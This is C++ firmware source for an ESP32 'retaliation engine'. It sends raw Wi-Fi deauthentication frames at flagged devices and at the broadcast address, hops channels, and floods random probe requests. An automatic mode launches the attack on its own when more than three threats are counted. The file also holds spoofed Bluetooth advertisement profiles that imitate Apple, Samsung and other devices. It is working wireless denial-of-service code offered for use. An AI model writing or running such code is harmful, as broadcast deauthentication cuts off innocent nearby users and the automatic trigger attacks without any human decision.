#include "retaliation.h"
#include "hardware.h"

#include <WiFi.h>
#include <esp_wifi.h>

RetaliationEngine retaliation;

extern "C" {
  esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);
  void esp_fill_random(void* buf, size_t len);
}

static const BLEProfile BLE_PROFILES[] = {
  {"AirPods Pro",    0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x01, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"AirPods Max",    0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x0A, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"AirTag",         0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x01, 0x19, 0x07, 0x01, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"Samsung Buds",   0x0075, {0x0B, 0xFF, 0x75, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Pixel Buds",     0x00E0, {0x0B, 0xFF, 0xE0, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Apple TV",       0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x05, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"Tile Tracker",   0x005D, {0x0B, 0xFF, 0x5D, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"SmartTag",       0x0075, {0x0B, 0xFF, 0x75, 0x00, 0x01, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x01}, 12},
  {"Xiaomi Mi",      0x0576, {0x0B, 0xFF, 0x76, 0x05, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Windows",        0x0006, {0x07, 0xFF, 0x06, 0x00, 0x03, 0x00, 0x00}, 7},
};

const int BLE_PROFILE_COUNT = 10;

struct DeauthFrame {
  uint16_t frameCtrl;
  uint16_t duration;
  uint8_t  da[6];
  uint8_t  sa[6];
  uint8_t  bssid[6];
  uint16_t seqCtrl;
  uint16_t reasonCode;
} __attribute__((packed));

static DeauthFrame makeDeauthFrame(const uint8_t* target) {
  DeauthFrame f;
  f.frameCtrl = 0x00C0;
  f.duration = 0;
  memcpy(f.da, target, 6);
  esp_fill_random(f.sa, 6);
  memcpy(f.bssid, target, 6);
  f.seqCtrl = 0;
  f.reasonCode = 1;
  return f;
}

void RetaliationEngine::begin() {
  _active = false;
  _mode = RETAL_IDLE;
  _packetsSent = 0;
  _autoRetaliate = false;
  _autoThreshold = ANOMALY_SCORE_TRIGGER;
}

void RetaliationEngine::task(void* param) {
  RetaliationEngine* eng = (RetaliationEngine*)param;
  TickType_t lastWake = xTaskGetTickCount();

  while (true) {
    if (eng->_active) {
      if (eng->_mode == RETAL_FULL || eng->_mode == RETAL_DEAUTH) {
        eng->sendDeauthFrames();
      }
      if (eng->_mode == RETAL_FULL) {
        eng->sendProbeFlood();
      }

      if (millis() - eng->_startTime > RETALIATION_DURATION_MS) {
        eng->_active = false;
        eng->_mode = RETAL_IDLE;
      }
    }

    if (eng->_autoRetaliate && !eng->_active) {
      int threats = db.getThreatCount();
      if (threats > 3) {
        eng->triggerFull();
      }
    }

    vTaskDelayUntil(&lastWake, pdMS_TO_TICKS(10));
  }
}

void RetaliationEngine::triggerFull() {
  if (_active) return;
  _mode = RETAL_FULL;
  _active = true;
  _startTime = millis();
  _packetsSent = 0;
  _deauthSent = 0;
  _probeSent = 0;
  _chanIdx = 0;
}

void RetaliationEngine::triggerDeauth() {
  if (_active) return;
  _mode = RETAL_DEAUTH;
  _active = true;
  _startTime = millis();
  _packetsSent = 0;
  _deauthSent = 0;
}

void RetaliationEngine::triggerStop() {
  _active = false;
  _mode = RETAL_IDLE;
}

uint32_t RetaliationEngine::getTimeRemaining() const {
  if (!_active) return 0;
  uint32_t elapsed = millis() - _startTime;
  if (elapsed >= RETALIATION_DURATION_MS) return 0;
  return RETALIATION_DURATION_MS - elapsed;
}

void RetaliationEngine::sendDeauthFrames() {
  uint32_t now = millis();

  if (now - _lastChannelChange > 100) {
    _chanIdx = (_chanIdx + 1) % 3;
    _currentChannel = _retChannels[_chanIdx];
    esp_wifi_set_channel(_currentChannel, WIFI_SECOND_CHAN_NONE);
    _lastChannelChange = now;
  }

  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

  int totalDevices = db.deviceCount();
  int targetsSent = 0;

  for (int i = 0; i < totalDevices && targetsSent < 3; i++) {
    DeviceRecord* d = db.getDevice(i);
    if (!d) continue;
    if (d->flags & DEVICE_OWNER) continue;
    if (d->channel != _currentChannel && d->channel != 0) continue;

    float threat = db.computeThreatScore(i);
    if (threat < ANOMALY_SCORE_TRIGGER) continue;

    DeauthFrame frame = makeDeauthFrame(d->mac);
    esp_wifi_80211_tx(WIFI_IF_STA, &frame, sizeof(frame), false);
    _packetsSent++;
    _deauthSent++;
    targetsSent++;
  }

  DeauthFrame bcast = makeDeauthFrame(broadcast);
  esp_wifi_80211_tx(WIFI_IF_STA, &bcast, sizeof(bcast), false);
  _packetsSent++;
  _deauthSent++;
}

void RetaliationEngine::sendProbeFlood() {
  uint8_t packet[128];
  memset(packet, 0, sizeof(packet));

  packet[0] = 0x40;
  packet[1] = 0x00;
  memset(&packet[4], 0xFF, 6);

  esp_fill_random(&packet[10], 6);
  packet[10] = (packet[10] & 0xFE) | 0x02;
  memset(&packet[16], 0xFF, 6);

  uint8_t ssidLen = (esp_random() % 16) + 1;
  packet[24] = 0;
  packet[25] = ssidLen;
  for (int j = 0; j < ssidLen; j++) {
    packet[26 + j] = 'a' + (esp_random() % 26);
  }

  esp_wifi_80211_tx(WIFI_IF_STA, packet, 24 + 2 + ssidLen, false);
  _packetsSent++;
  _probeSent++;
}
